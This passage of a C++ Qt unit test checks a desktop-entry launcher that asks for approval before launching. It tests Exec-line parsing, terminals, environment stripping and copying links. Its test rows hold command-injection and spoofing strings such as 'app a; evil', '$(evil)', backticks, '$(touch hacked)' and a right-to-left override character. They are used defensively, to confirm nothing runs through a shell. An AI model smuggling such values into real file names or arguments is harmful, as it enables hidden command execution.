            list("WINEPREFIX=/home/a/.wine", "wine", R"(C:\Tom's R&D $1; #2~.lnk)"), true);
        row("quotes in a path", R"(env WINEPREFIX="/home/a/.wine" wine /home/a/\\"My\\ Game\\".lnk)",
            list("WINEPREFIX=/home/a/.wine", "wine", R"(/home/a/"My Game".lnk)"), true);
        row("whole arguments in quotes, as later versions write",
            R"(env "WINEPREFIX=/home/a b/.wine" wine "C:\\\\ProgramData\\\\Start Menu\\\\a.lnk")",
            list("WINEPREFIX=/home/a b/.wine", "wine", R"(C:\ProgramData\Start Menu\a.lnk)"), false);
    }

    void linksOfWine()
    {
        QFETCH(QByteArray, exec);
        QFETCH(QStringList, arguments);
        QFETCH(bool, isFaulty);
        installProgram(QStringLiteral("env"));
        QVERIFY(put("a.desktop", app(exec, "StartupNotify=true\nStartupWMClass=a.exe\n")));
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAllowed);
        QVERIFY(nothingStarted());
        const AppLinkResult asked = wait(m_links->inspect("a.desktop"));
        QVERIFY2(asked.error == Error::NoError, qPrintable(asked.reason));
        QCOMPARE(asked.info.command, QStringList{program(QStringLiteral("env"))} + arguments);
        QCOMPARE(asked.info.hasFaultyLine, isFaulty);
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAllowed);
        QVERIFY(nothingStarted());
        QCOMPARE(wait(m_links->allow("a.desktop", asked.info.token)).error, Error::NoError);
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NoError);
        QCOMPARE(takeStarted().arguments, asked.info.command);
    }

    /// The launcher takes the first key too, and `makeAppLink()` copies its apps
    /// with no question.
    void firstKeyCounts()
    {
        const QByteArray folder = QFile::encodeName(s_guard->home());
        QVERIFY(QDir().mkpath(s_guard->home() + QLatin1String("/work")));
        QVERIFY(put("a.desktop",
                    app("app a %i",
                        "Path=" + folder
                            + "/work\nIcon=i\nTerminal=false\nTryExec=app\nActions=x;\nType=Link\nIcon=j\nActions="
                              "\nExec=app b\nPath="
                            + folder
                            + "\nTerminal=true\nTryExec=none\n[Desktop Action x]\nName=X\nExec=app c\nExec=app d\n")));
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NoError);
        const Started started = takeStarted();
        QCOMPARE(started.arguments, (list(program(), "a", "--icon", "i")));
        QCOMPARE(started.folder, QString(s_guard->home() + QLatin1String("/work")));
        QCOMPARE(wait(m_links->launch("a.desktop", QStringLiteral("x"))).error, Error::NoError);
        QCOMPARE(takeStarted().arguments, (list(program(), "c")));
    }

    /// Lines that try to start something else than the question shows.
    void hostileLines_data()
    {
        QTest::addColumn<QByteArray>("exec");
        QTest::addColumn<QStringList>("arguments");
        QTest::addColumn<QString>("shown");
        const auto row = [](const char* name, const QByteArray& exec, const QStringList& arguments,
                            const QString& shown) {
            QTest::newRow(name) << exec << arguments << shown;
        };
        row("second command", "app a; evil", list("a;", "evil"), QStringLiteral("\"a;\" evil"));
        row("command substitution", "app $(evil) `evil`", list("$(evil)", "`evil`"),
            QStringLiteral("\"\\$(evil)\" \"\\`evil\\`\""));
        row("line break", "app a\\nevil", list("a", "evil"), QStringLiteral("a evil"));
        row("line break in quotes", "app $a \"b\\nevil\"", list("$a", "b\nevil"),
            QStringLiteral("\"\\$a\" \"b\\u{A}evil\""));
        row("quotes that hide a space", "app a\" \"b", list("a b"), QStringLiteral("\"a b\""));
        row("escaped quotes", R"(app a\\" \\"b)", list("a\"", "\"b"), QStringLiteral("\"a\\\"\" \"\\\"b\""));
        row("backslash before the last quote", R"(app "a\\\\" b\\ c)", list("a\\", "b c"),
            QStringLiteral("\"a\\\\\" \"b c\""));
        row("quote with no end", "app \"a evil", list("a evil"), QStringLiteral("\"a evil\""));
        row("backslash at the end", R"(app a\\)", list("a\\"), QStringLiteral("\"a\\\\\""));
        row("text from right to left", "app ;\xE2\x80\xAEx", list(";\xE2\x80\xAEx"), QStringLiteral("\";\\u{202E}x\""));
        row("other blank",
            "app ;a\xC2\xA0"
            "b",
            list(";a", "b"), QStringLiteral("\";a\" b"));
        row("backslashes that nobody escaped", R"(app C:\\a\\ b\\(c\\))", list("C:\\a\\", "b\\(c\\)"),
            QStringLiteral("\"C:\\\\a\\\\\" \"b\\\\(c\\\\)\""));
        row("escaped semicolon", R"(app $a "b\; c")", list("$a", "b; c"), QStringLiteral("\"\\$a\" \"b; c\""));
        row("empty argument", "app \"\" ;", list("", ";"), QStringLiteral("\"\" \";\""));
        row("name in a script", "app -c \"evil '%c'\"", list("-c", "evil ''"), QStringLiteral("-c \"evil ''\""));
        row("name in pieces", "app %\"c\" ;", list("Test app", ";"), QStringLiteral("\"Test app\" \";\""));
        row("name before the program", "\"%c\"app ;", list(";"), QStringLiteral("\";\""));
    }

    void hostileLines()
    {
        QFETCH(QByteArray, exec);
        QFETCH(QStringList, arguments);
        QFETCH(QString, shown);
        installProgram(QStringLiteral("evil"));
        QVERIFY(put("a.desktop", app(exec)));
        const AppLinkResult asked = wait(m_links->inspect("a.desktop"));
        QVERIFY2(asked.error == Error::NoError, qPrintable(asked.reason));
        QVERIFY(!asked.isAllowed);
        QVERIFY(asked.info.hasFaultyLine);
        QCOMPARE(asked.info.command, QStringList{program()} + arguments);
        QCOMPARE(asked.info.commandText, QString(program() + u' ' + shown));
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAllowed);
        QVERIFY(nothingStarted());
        QCOMPARE(wait(m_links->allow("a.desktop", asked.info.token)).error, Error::NoError);
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NoError);
        QCOMPARE(takeStarted().arguments, asked.info.command);
        QVERIFY(put("a.desktop", app(exec + ' ')));
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAllowed);
    }

    /// The two characters of the code do not stand together in the file, but the
    /// path and the name are parts of the command.
    void codeInPiecesNeedsAnApprovalForEachValue()
    {
        for (const QByteArray& exec : {QByteArray("app %\"k\""), QByteArray("app \"%\"k"), QByteArray("app %\"\"k")}) {
            QVERIFY(put("a.desktop", app(exec)));
            QCOMPARE(allow("a.desktop").error, Error::NoError);
            QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NoError);
            QCOMPARE(takeStarted().arguments, (list(program(), QFile::decodeName(entryPath("a.desktop")))));
            QVERIFY(put("b.desktop", app(exec)));
            QCOMPARE(wait(m_links->launch("b.desktop")).error, Error::NotAllowed);
        }
        QVERIFY(put("c.desktop", app("app %\"c\"", "Name[de]=Andere\n")));
        QCOMPARE(allow("c.desktop").error, Error::NoError);
        qputenv("LC_ALL", "de_DE.UTF-8");
        QCOMPARE(wait(m_links->launch("c.desktop")).error, Error::NotAllowed);
        QVERIFY(nothingStarted());
    }

    /// No action starts that the question did not show with its command. Each
    /// file has all the actions, and only the second one has an action with a
    /// location, because its approval ends with another name or language.
    void eachActionThatStartsWasShown_data()
    {
        QTest::addColumn<bool>("hasLocation");
        QTest::newRow("no location") << false;
        QTest::newRow("location") << true;
    }

    void eachActionThatStartsWasShown()
    {
        QFETCH(bool, hasLocation);
        QByteArrayList ids{"plain",  "german",  "both",     "nameless",  "later",    "wrong",
                           "faulty", "no-exec", "no-group", "huge-name", "too-long", "mark"};
        QByteArray groups =
            "[Desktop Action plain]\nName=Plain\nExec=app --plain\n"
            "[Desktop Action german]\nName[de]=Deutsch\nExec=app --german\n"
            "[Desktop Action both]\nName=Both\nName[de]=Beide\nExec=app --both\n"
            "[Desktop Action nameless]\nExec=app --nameless\n"
            "[Desktop Action later]\nName=Later\nExec=later --later\n"
            "[Desktop Action wrong]\nName=Wrong\nExec=A=b app\n"
            "[Desktop Action faulty]\nName=Faulty\nExec=app --fau\"lty\"\n"
            "[Desktop Action no-exec]\nName=No\n"
            "[Desktop Action not-listed]\nName=Not\nExec=app --not-listed\n"
            "[Desktop Action mark]\nName[fr]=\nExec=app --mark\n"
            "[Desktop Action huge-name]\nName="
            + QByteArray(5000, 'n') + "\nExec=app --huge-name\n[Desktop Action too-long]\nName=Long\nExec=app --long "
            + (hasLocation ? QByteArray("%k").repeated(65) : QByteArray(5000, 'x')) + '\n';
        for (int i = 0; i < 40; ++i) {
            ids.append("n" + QByteArray::number(i));
            groups += "[Desktop Action " + ids.constLast() + "]\nName=N\nExec=app --" + ids.constLast() + '\n';
        }
        const QByteArray longName = QByteArray(240, 'x') + ".desktop";
        QVERIFY(put(longName, app("app", "Actions=" + ids.join(';') + ";\n" + groups)));
        ids.append("not-listed");

        const AppLinkResult asked = wait(m_links->inspect(longName));
        QVERIFY2(asked.error == Error::NoError, qPrintable(asked.reason));
        for (const AppLinkAction& action : asked.info.actions) {
            QVERIFY(!action.commandText.isEmpty());
            QVERIFY(!action.name.isEmpty());
        }
        QCOMPARE(wait(m_links->allow(longName, asked.info.token)).error, Error::NoError);

        const auto startEach = [&](const QByteArray& name) {
            QStringList started;
            for (const QByteArray& id : std::as_const(ids)) {
                const QString action = QString::fromLatin1(id);
                if (wait(m_links->launch(name, action)).error != Error::NoError) {
                    continue;
                }
                const QString command = takeStarted().arguments.join(u' ');
                const auto shown = std::ranges::find(asked.info.actions, action, &AppLinkAction::id);
                if (shown == asked.info.actions.cend() || shown->error == Error::InvalidCommand
                    || !command.endsWith(shown->commandText)) {
                    started.append(QLatin1String("NOT SHOWN: ") + command.left(100));
                }
                started.append(action);
            }
            return started;
        };
        const auto fault = [](const QStringList& started) {
            return started.filter(QLatin1String("NOT SHOWN")).join(u'\n');
        };
        QStringList started = startEach(longName);
        QVERIFY2(fault(started).isEmpty(), qPrintable(fault(started)));
        QVERIFY(started.contains(QLatin1String("faulty")) && !started.contains(QLatin1String("wrong")));
        QVERIFY(started.contains(QLatin1String("german")) && !started.contains(QLatin1String("later")));

        installProgram(QStringLiteral("later"));
        qputenv("LC_ALL", "de_DE.UTF-8");
        started = startEach(longName);
        QVERIFY2(fault(started).isEmpty(), qPrintable(fault(started)));
        QVERIFY(started.contains(QLatin1String("later")));

        QCOMPARE(::rename(entryPath(longName).constData(), entryPath("a.desktop").constData()), 0);
        for (const char* language : {"de_DE.UTF-8", "fr_FR.UTF-8", "en_US.UTF-8", "C"}) {
            qputenv("LC_ALL", language);
            started = startEach("a.desktop");
            QVERIFY2(fault(started).isEmpty(), qPrintable(fault(started)));
            QCOMPARE(started.isEmpty(), hasLocation);
        }
    }

    void workingFolderShowsWhatIsInvisible()
    {
        const QString folder = s_guard->home() + QStringLiteral("/a\u200Bb");
        QVERIFY(QDir().mkpath(folder));
        QVERIFY(put("a.desktop", app("app", "Path=" + QFile::encodeName(folder) + '\n')));
        QCOMPARE(wait(m_links->inspect("a.desktop")).info.workingFolder,
                 QString(u'"' + s_guard->home() + QLatin1String("/a\\u{200B}b\"")));
    }

    /// A value of the file can have a megabyte.
    void reasonsAreShort()
    {
        const QByteArray huge(100'000, 'x');
        QVERIFY(put("try.desktop", app("app", "TryExec=" + huge + '\n')));
        QVERIFY(put("path.desktop", app("app", "Path=/" + huge + '\n')));
        AppLinkResult result = wait(m_links->inspect("try.desktop"));
        QCOMPARE(result.error, Error::ProgramMissing);
        QVERIFY2(result.reason.size() < 1000, qPrintable(QString::number(result.reason.size())));
        QVERIFY(result.reason.contains(QLatin1String("TryExec")));
        result = wait(m_links->inspect("path.desktop"));
        QCOMPARE(result.error, Error::WorkingFolderMissing);
        QVERIFY2(result.reason.size() < 1000, qPrintable(QString::number(result.reason.size())));
        result = wait(m_links->makeLocationLink(QLatin1String("x:") + QString::fromLatin1(huge), QStringLiteral("a")));
        QCOMPARE(result.error, Error::RefusedAddress);
        QVERIFY(result.reason.size() < 1000);
        QVERIFY(result.reason.contains(QLatin1String("only http")));
    }

    void textsAreSafeToShow()
    {
        const QByteArray mark = "\xE2\x80\xAE"; // U+202E
        QVERIFY(put("a.desktop",
                    "[Desktop Entry]\nType=Application\nName=Photo" + mark + "gnp\\nx\nExec=app a" + mark
                        + "b\nActions=x;\n[Desktop Action x]\nName=New" + mark + "x\nExec=app\n"));
        const AppLinkInfo info = wait(m_links->inspect("a.desktop")).info;
        QCOMPARE(info.displayName, QStringLiteral("Photo\uFFFDgnp\uFFFDx"));
        QCOMPARE(info.commandText, program() + QStringLiteral(" \"a\\u{202E}b\""));
        QCOMPARE(info.command[1], QStringLiteral("a\u202Eb"));
        QCOMPARE(info.actions[0].name, QStringLiteral("New\uFFFDx"));
        // A reason too.
        QVERIFY(put("b.desktop", app("none" + mark + "x")));
        const AppLinkResult result = wait(m_links->inspect("b.desktop"));
        QCOMPARE(result.error, Error::ProgramMissing);
        QVERIFY(result.reason.contains(QStringLiteral("none\uFFFDx")));
    }

    void nameOfTheFileWhenTheAppHasNone()
    {
        QVERIFY(put("a.desktop", "[Desktop Entry]\nType=Application\nExec=app\n"));
        QCOMPARE(wait(m_links->inspect("a.desktop")).info.displayName, QStringLiteral("a.desktop"));
    }

    // --- The start ---

    void nothingReadsAnArgumentAgain()
    {
        const QByteArray name = "x\"; $(touch hacked) `cmd` && a | b > c * ~ %f %% '";
        QVERIFY(put("a b $(x) %u.desktop",
                    "[Desktop Entry]\nType=Application\nName=" + name
                        + "\nIcon=$HOME x\nExec=app %c %k %i \"\\\\$HOME\" \"a\\nb\" \"*\"\n"));
        QCOMPARE(allow("a b $(x) %u.desktop").error, Error::NoError);
        QCOMPARE(wait(m_links->launch("a b $(x) %u.desktop")).error, Error::NoError);
        QCOMPARE(takeStarted().arguments,
                 (list(program(), QString::fromLatin1(name), s_guard->desktop() + QLatin1String("/a b $(x) %u.desktop"),
                       "--icon", "$HOME x", "$HOME", "a\nb", "*")));
        QCOMPARE(names(), QStringList{QStringLiteral("a b $(x) %u.desktop")});
    }

    void locationThatIsNotUtf8()
    {
        const QByteArray name = "caf\xE9 1.desktop";
        QVERIFY(put(name, app("app %k")));
        QCOMPARE(allow(name).error, Error::NoError);
        QCOMPARE(wait(m_links->launch(name)).error, Error::NoError);
        QCOMPARE(takeStarted().arguments[1],
                 QLatin1String("file://") + s_guard->desktop() + QLatin1String("/caf%E9%201.desktop"));
    }

    void childGetsOnlyWhatItNeeds()
    {
        QVERIFY(put("a.desktop", app("app", "Path=" + root() + "/system\n")));
        QVERIFY(put("b.desktop", app("app b")));
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        QCOMPARE(allow("b.desktop").error, Error::NoError);
        // A file that this program forgot to protect.
        const int open = ::open(entryPath("a.desktop").constData(), O_RDONLY);
        QVERIFY(open >= 0);
        qputenv("XDG_ACTIVATION_TOKEN", "old");
        qputenv("DESKTOP_STARTUP_ID", "old");

        QCOMPARE(wait(m_links->launch("a.desktop", {}, QStringLiteral("to ken"))).error, Error::NoError);
        Started started = takeStarted();
        QCOMPARE(started.folder, s_guard->root() + QLatin1String("/system"));
        QCOMPARE(started.files, QStringList());
        QCOMPARE(started.input, QStringLiteral("/dev/null"));
        QCOMPARE(started.tokens.value("XDG_ACTIVATION_TOKEN"), QByteArray("to ken"));
        QCOMPARE(started.tokens.value("DESKTOP_STARTUP_ID"), QByteArray("to ken"));
        QCOMPARE(qgetenv("XDG_ACTIVATION_TOKEN"), QByteArray("old"));

        QCOMPARE(wait(m_links->launch("b.desktop")).error, Error::NoError);
        started = takeStarted();
        ::close(open);
        QCOMPARE(started.folder, s_guard->home());
        QCOMPARE(started.files, QStringList());
        QVERIFY(started.tokens.isEmpty());
    }

    void childGetsNoVariableOfTheShell()
    {
        const QByteArrayList always{"WAYLAND_SOCKET", "NOTIFY_SOCKET", "LISTEN_FDS",  "LISTEN_PID",
                                    "LISTEN_FDNAMES", "WATCHDOG_USEC", "WATCHDOG_PID"};
        for (const QByteArray& name : always) {
            qputenv(name.constData(), "x");
        }
        qputenv("APP_LINK_OF_THE_SHELL", "x");
        qputenv("APP_LINK_OF_THE_USER", "x");
        QVERIFY(put("a.desktop", app("app")));
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NoError);
        const QByteArrayList before = takeStarted().variables;
        QSignalSpy changes(m_links.get(), &AppLinks::removedVariablesChanged);
        m_links->setRemovedVariables({QStringLiteral("APP_LINK_OF_THE_SHELL"), QStringLiteral("NONE")});
        m_links->setRemovedVariables({QStringLiteral("APP_LINK_OF_THE_SHELL"), QStringLiteral("NONE")});
        QCOMPARE(changes.size(), 1);
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NoError);
        const QByteArrayList after = takeStarted().variables;
        for (const QByteArray& name : always) {
            QCOMPARE(qgetenv(name.constData()), QByteArray("x")); // the shell keeps its own
            qunsetenv(name.constData());
        }
        qunsetenv("APP_LINK_OF_THE_SHELL");
        qunsetenv("APP_LINK_OF_THE_USER");
        for (const QByteArray& name : always) {
            QVERIFY2(!before.contains(name + "=x"), name.constData());
        }
        QVERIFY(before.contains("APP_LINK_OF_THE_SHELL=x"));
        QVERIFY(!after.contains("APP_LINK_OF_THE_SHELL=x"));
        QVERIFY(after.contains("APP_LINK_OF_THE_USER=x"));
    }

    /// The net under these tests: no program outside of the folder starts.
    void otherProgramsCannotStart()
    {
        QVERIFY(QDir().mkpath(s_guard->root() + QLatin1String("/output.d")));
        const QString other = s_guard->root() + QLatin1String("/output.d/app");
        QFile::remove(other);
        QVERIFY(QFile::copy(program(), other));
        QVERIFY(put("a.desktop", app(QFile::encodeName(other))));
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::StartFailed);
        QVERIFY(nothingStarted());
    }

    void startFaults_data()
    {
        QTest::addColumn<QByteArray>("text");
        QTest::addColumn<Error>("error");
        const auto row = [](const char* name, const QByteArray& text, Error error) {
            QTest::newRow(name) << text << error;
        };
        row("no Exec", "[Desktop Entry]\nType=Application\nName=a\n", Error::InvalidCommand);
        row("only D-Bus", "[Desktop Entry]\nType=Application\nName=a\nDBusActivatable=true\n", Error::InvalidCommand);
        row("empty Exec", app(""), Error::InvalidCommand);
        row("no program", app("\"\" a"), Error::InvalidCommand);
        row("variable for the program", app("A=b app"), Error::InvalidCommand);
        row("relative program", app("./app"), Error::InvalidCommand);
        row("relative program in a faulty line", app("bin/app $a"), Error::InvalidCommand);
        row("NUL", app(QByteArray("app $a\0b", 8)), Error::InvalidCommand);
        row("long line", app("app " + QByteArray(5000, 'x')), Error::InvalidCommand);
        row("shell signs", app("app; app"), Error::ProgramMissing);
        row("bytes that are not UTF-8", app("app \xE9"), Error::InvalidCommand);
        row("missing program", app("none"), Error::ProgramMissing);
        row("missing path", app("/none/app"), Error::ProgramMissing);
        row("program with no right", app("no-right"), Error::ProgramMissing);
        row("program that is a folder", app("folder"), Error::ProgramMissing);
        row("missing TryExec", app("app", "TryExec=none\n"), Error::ProgramMissing);
        row("relative TryExec", app("app", "TryExec=bin/app\n"), Error::ProgramMissing);
        row("terminal", app("app", "Terminal=true\n"), Error::NoTerminal);
        row("missing folder", app("app", "Path=/none\n"), Error::WorkingFolderMissing);
        row("relative folder", app("app", "Path=.\n"), Error::WorkingFolderMissing);
        row("folder that is no text", app("app", "Path=/a\xff\n"), Error::WorkingFolderMissing);
        row("folder that is a file", app("app", "Path=/etc/passwd\n"), Error::WorkingFolderMissing);
        row("no program format", app("text"), Error::StartFailed);
    }

    void startFaults()
    {
        QFETCH(QByteArray, text);
        QFETCH(Error, error);
        QVERIFY(putAt(root() + "/bin/no-right", "x"));
        QVERIFY(QDir().mkpath(program(QStringLiteral("folder"))));
        // A shell would run it as a script.
        QVERIFY(putAt(root() + "/bin/text", "app started-by-a-shell\n"));
        QCOMPARE(::chmod(QByteArray(root() + "/bin/text").constData(), 0700), 0);
        // The approval comes first, and an app that cannot start gets none
        // from inspect().
        QVERIFY(put("a.desktop", text));
        const AppLinkResult asked = wait(m_links->inspect("a.desktop"));
        QCOMPARE(asked.error, error == Error::StartFailed ? Error::NoError : error);
        const QByteArray token = QCryptographicHash::hash(text, QCryptographicHash::Sha256);
        QCOMPARE(wait(m_links->allow("a.desktop", token)).error, Error::NoError);
        const AppLinkResult result = wait(m_links->launch("a.desktop"));
        QCOMPARE(result.error, error);
        QVERIFY(!result.reason.isEmpty());
        QVERIFY(nothingStarted());
    }

    void pathWithARelativeFolder()
    {
        QVERIFY(put("a.desktop", app("app")));
        const QString before = QDir::currentPath();
        QVERIFY(QDir::setCurrent(s_guard->root() + QLatin1String("/bin")));
        qputenv("PATH", ".::bin");
        QCOMPARE(wait(m_links->inspect("a.desktop")).error, Error::ProgramMissing);
        QDir::setCurrent(before);
    }

    void terminals()
    {
        QVERIFY(put("a.desktop", app("app \"a b\"", "Terminal=true\n")));
        const AppLinkResult without = wait(m_links->inspect("a.desktop"));
        QCOMPARE(without.error, Error::NoTerminal);

        installProgram(QStringLiteral("term"));
        qputenv("TERMINAL", "none");
        QCOMPARE(wait(m_links->inspect("a.desktop")).error, Error::NoTerminal);
        // It can divide the command again, so it gets only one word.
        qputenv("TERMINAL", "term");
        AppLinkResult other = wait(m_links->inspect("a.desktop"));
        QCOMPARE(other.error, Error::NoTerminal);
        QVERIFY(other.reason.contains(QLatin1String("divide")));
        QVERIFY(put("one.desktop", app("app", "Terminal=true\n")));
        other = wait(m_links->inspect("one.desktop"));
        QCOMPARE(other.info.command, (list(program(QStringLiteral("term")), "-e", program())));
        installProgram(QStringLiteral("my app"));
        QVERIFY(put("space.desktop", app("\"my app\"", "Terminal=true\n")));
        QCOMPARE(wait(m_links->inspect("space.desktop")).error, Error::NoTerminal);

        // This one replaces "$NAME" in each word.
        installProgram(QStringLiteral("konsole"));
        qputenv("TERMINAL", "konsole");
        QCOMPARE(wait(m_links->inspect("a.desktop")).error, Error::NoTerminal);
        QCOMPARE(wait(m_links->inspect("one.desktop")).error, Error::NoError);

        installProgram(QStringLiteral("xterm"));
        qputenv("TERMINAL", "xterm");
        // A shell reads one word, when its start fails.
        QCOMPARE(wait(m_links->inspect("space.desktop")).error, Error::NoTerminal);
        QStringList command = list(program(QStringLiteral("xterm")), "-e", program(), "a b");
        const AppLinkResult asked = wait(m_links->inspect("a.desktop"));
        QCOMPARE(asked.info.command, command);
        QVERIFY(asked.info.isInTerminal);
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NoError);
        QCOMPARE(takeStarted().arguments, command);

        // The terminal could find another program under the name.
        QVERIFY(put("missing.desktop", app("missing-app a", "Terminal=true\n")));
        QCOMPARE(wait(m_links->inspect("missing.desktop")).error, Error::ProgramMissing);

        installProgram(QStringLiteral("xdg-terminal-exec"));
        command = list(program(QStringLiteral("xdg-terminal-exec")), program(), "a b");
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NoError);
        QCOMPARE(takeStarted().arguments, command);
    }

    void terminalOfTheShell()
    {
        QVERIFY(put("a.desktop", app("app \"a \\\\$(b)\"", "Terminal=true\n")));
        QVERIFY(put("plain.desktop", app("app")));
        for (const char* name : {"xdg-terminal-exec", "xterm", "of-the-shell"}) {
            installProgram(QString::fromLatin1(name));
        }
        qputenv("TERMINAL", "xterm");
        QSignalSpy changes(m_links.get(), &AppLinks::terminalCommandChanged);
        m_links->setTerminalCommand(list("of-the-shell", "--class", "a b", "-e"));
        m_links->setTerminalCommand(list("of-the-shell", "--class", "a b", "-e"));
        QCOMPARE(changes.size(), 1);
        const QStringList command =
            list(program(QStringLiteral("of-the-shell")), "--class", "a b", "-e", program(), "a $(b)");
        const AppLinkInfo info = wait(m_links->inspect("a.desktop")).info;
        QCOMPARE(info.command, command);
        QVERIFY(info.commandText.startsWith(command[0] + QLatin1String(" --class \"a b\" -e ")));
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NoError);
        QCOMPARE(takeStarted().arguments, command);
        QCOMPARE(wait(m_links->inspect("plain.desktop")).info.command, QStringList{program()});

        // A wrong value does not fall back to a terminal that the shell did not select.
        for (const QStringList& wrong : {list("none", "-e"), list("bin/xterm", "-e"), list("")}) {
            m_links->setTerminalCommand(wrong);
            const AppLinkResult result = wait(m_links->launch("a.desktop"));
            QCOMPARE(result.error, Error::NoTerminal);
            QVERIFY(result.reason.contains(QLatin1String("terminalCommand")));
        }
        m_links->setTerminalCommand({});
        QCOMPARE(wait(m_links->inspect("a.desktop")).info.command[0], program(QStringLiteral("xdg-terminal-exec")));
    }

    void actions()
    {
        const QByteArray text = app("app",
                                    "Actions=new;\n[Desktop Action new]\nName=New\nExec=app --new\n"
                                    "[Desktop Action hidden]\nName=Hidden\nExec=app --hidden\n");
        QVERIFY(put("a.desktop", text));
        QCOMPARE(wait(m_links->launch("a.desktop", QStringLiteral("new"))).error, Error::NotAllowed);
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        QCOMPARE(wait(m_links->launch("a.desktop", QStringLiteral("new"))).error, Error::NoError);
        QCOMPARE(takeStarted().arguments, (list(program(), "--new")));
        for (const QString& action : {QStringLiteral("none"), QStringLiteral("hidden")}) {
            QCOMPARE(wait(m_links->launch("a.desktop", action)).error, Error::UnknownAction);
        }
        QVERIFY(nothingStarted());
    }

    // --- New links ---

    void appLinkFromTheMenu()
    {
        const QByteArray text = app("app from-menu");
        const QByteArray source = root() + "/system/applications/x.desktop";
        QVERIFY(putAt(source, text));
        AppLinkResult result = wait(m_links->makeAppLink(QFile::decodeName(source), QStringLiteral("My.app")));
        QVERIFY2(result.error == Error::NoError, qPrintable(result.reason));
        QCOMPARE(result.fileName, QByteArray("My.app.desktop"));
        QVERIFY(result.isAllowed);
        QVERIFY(result.reason.isEmpty());
        QCOMPARE(content("My.app.desktop"), text);
        QCOMPARE(wait(m_links->launch("My.app.desktop")).error, Error::NoError);
        QCOMPARE(takeStarted().arguments, (list(program(), "from-menu")));

        result = wait(m_links->makeAppLink(QFile::decodeName(source), QStringLiteral("My.app")));
        QCOMPARE(result.fileName, QByteArray("My.app 2.desktop"));
        result = wait(m_links->makeAppLink(QFile::decodeName(source), QString(300, u'x')));
        QCOMPARE(result.fileName, QByteArray(247, 'x') + ".desktop");
    }

    void appLinkWithALocation()
    {
        const QByteArray source = root() + "/system/applications/x.desktop";
        QVERIFY(putAt(source, app("app %k")));
        const AppLinkResult result = wait(m_links->makeAppLink(QFile::decodeName(source), QStringLiteral("My.app")));
        QVERIFY2(result.isAllowed, qPrintable(result.reason));
        QCOMPARE(wait(m_links->launch("My.app.desktop")).error, Error::NoError);
        QCOMPARE(takeStarted().arguments[1], s_guard->desktop() + QLatin1String("/My.app.desktop"));
        QCOMPARE(::rename(entryPath("My.app.desktop").constData(), entryPath("b.desktop").constData()), 0);
        QCOMPARE(wait(m_links->launch("b.desktop")).error, Error::NotAllowed);
    }

    void appOfTheUserAndLinkInAnApplicationFolder()
    {
        const QByteArray folder = root() + "/home/.local/share/applications";
        QVERIFY(QDir().mkpath(QFile::decodeName(folder)));
        QVERIFY(putAt(folder + "/own.desktop", app("app own")));
        QVERIFY(putAt(root() + "/home/elsewhere.desktop", app("app elsewhere")));
        QCOMPARE(::symlink("../../../elsewhere.desktop", QByteArray(folder + "/link.desktop").constData()), 0);
        for (const char* name : {"/own.desktop", "/link.desktop"}) {
            QVERIFY(wait(m_links->makeAppLink(QFile::decodeName(folder + name), QStringLiteral("a"))).isAllowed);
        }
    }

    void sourceElsewhereGetsNoApproval_data()
    {
        QTest::addColumn<QByteArray>("source");
        QTest::newRow("other folder") << QByteArray("/home/a.desktop");
        QTest::newRow("path out of the folder") << QByteArray("/system/applications/../../home/a.desktop");
        QTest::newRow("linked folder") << QByteArray("/system/applications/out/a.desktop");
    }

    void sourceElsewhereGetsNoApproval()
    {
        QFETCH(QByteArray, source);
        QVERIFY(putAt(root() + "/home/a.desktop", app("app")));
        QCOMPARE(::symlink(QByteArray(root() + "/home").constData(),
                           QByteArray(root() + "/system/applications/out").constData()),
                 0);
        const AppLinkResult result =
            wait(m_links->makeAppLink(QFile::decodeName(root() + source), QStringLiteral("a")));
        QCOMPARE(result.error, Error::NoError);
        QCOMPARE(result.fileName, QByteArray("a.desktop"));
        QVERIFY(!result.isAllowed);
        QVERIFY(!result.reason.isEmpty());
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAllowed);
    }

    void unusableSources_data()
    {
        QTest::addColumn<QByteArray>("source");
        QTest::addColumn<Error>("error");
        QTest::newRow("missing") << QByteArray("/system/applications/none.desktop") << Error::FileMissing;
        QTest::newRow("missing folder") << QByteArray("/none/a.desktop") << Error::FileMissing;
        QTest::newRow("folder") << QByteArray("/system/applications/folder.desktop") << Error::NotAnApp;
        QTest::newRow("location link") << QByteArray("/system/applications/place.desktop") << Error::NotAnApp;
        QTest::newRow("other name") << QByteArray("/system/applications/a.txt") << Error::NotAnApp;
    }

    void unusableSources()
    {
        QFETCH(QByteArray, source);
        QFETCH(Error, error);
        const QByteArray folder = root() + "/system/applications";
        QVERIFY(QDir().mkpath(QFile::decodeName(folder + "/folder.desktop")));
        QVERIFY(putAt(folder + "/place.desktop", "[Desktop Entry]\nType=Link\nURL=a:b\n"));
        QVERIFY(putAt(folder + "/a.txt", app("app")));
        QCOMPARE(wait(m_links->makeAppLink(QFile::decodeName(root() + source), QStringLiteral("a"))).error, error);
        QCOMPARE(wait(m_links->makeAppLink(QStringLiteral("a.desktop"), QStringLiteral("a"))).error, Error::NotAnApp);
        QCOMPARE(names(), QStringList());
    }

    /// The approval is for the bytes that were written.
    void sourceChangesDuringTheCopy()
    {
        const QByteArray source = root() + "/system/applications/x.desktop";
        QVERIFY(putAt(source, app("app good")));
        bool changed = false;
        SystemCalls::setAfterOpen("a.desktop", [&] { // the new file
            changed = putAt(source, app("app bad"));
        });
